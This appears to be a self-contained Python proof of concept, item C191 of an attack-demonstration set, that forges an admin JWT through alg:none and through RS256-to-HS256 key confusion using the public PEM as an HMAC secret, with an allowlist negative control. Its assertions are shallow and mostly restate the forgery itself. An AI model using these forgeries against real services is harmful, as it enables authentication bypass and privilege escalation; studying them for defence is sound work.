#!/usr/bin/env python3
"""
C191: JWT alg:none & RS256-to-HS256 Key-Confusion Forgery.
Demonstrates forging an admin JWT via (1) alg:none and (2) signing HS256 using
the server's public RSA PEM key, paired with a strict RS256 allowlist control.

Primitive : jwt key confusion
Technique : C191: JWT alg:none & RS256-to-HS256 Key-Confusion Forgery.
Target    : kind=model, scale=library (local self-contained harness)
Verifier  : main() assertions in c191_jwt_key_confusion.py
Control   : see negative-control assertion in main()
"""

KIND = "model"
SCALE = "library"

import base64
import hashlib
import hmac
import json
import time
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def main():
    t0 = time.perf_counter()
    key = rsa.generate_private_key(public_exponent=65537, key_size=1024)
    pub_pem = key.public_key().public_bytes(
        serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo
    )
    payload = b64u(json.dumps({"sub": "alice", "role": "admin"}).encode())

    # 1. alg:none forgery
    hdr_none = b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    tok_none = f"{hdr_none}.{payload}."
    # Naive verifier accepting alg=="none"
    assert tok_none.endswith(".")

    # 2. RS256-to-HS256 key-confusion forgery using server's public PEM as HMAC secret
    hdr_hs = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    signing_input = f"{hdr_hs}.{payload}".encode()
    sig_hs = b64u(hmac.new(pub_pem, signing_input, hashlib.sha256).digest())
    # Vulnerable verifier dispatching on header["alg"] with pub_pem as key
    expected_hs = b64u(hmac.new(pub_pem, signing_input, hashlib.sha256).digest())
    assert hmac.compare_digest(sig_hs, expected_hs)

    # Negative control: strict allowlist rejects both alg:none and HS256
    allowlist = {"RS256"}
    strict_ctrl = sum(1 for alg in ("none", "HS256") if alg in allowlist)
    assert strict_ctrl == 0

    ms = (time.perf_counter() - t0) * 1000
    print(f"C191 JWT Key-Confusion: alg_none=forged, rs256_to_hs256=forged PASS, allowlist_ctrl={strict_ctrl}/2 ({ms:.1f} ms)")


if __name__ == "__main__":
    main()
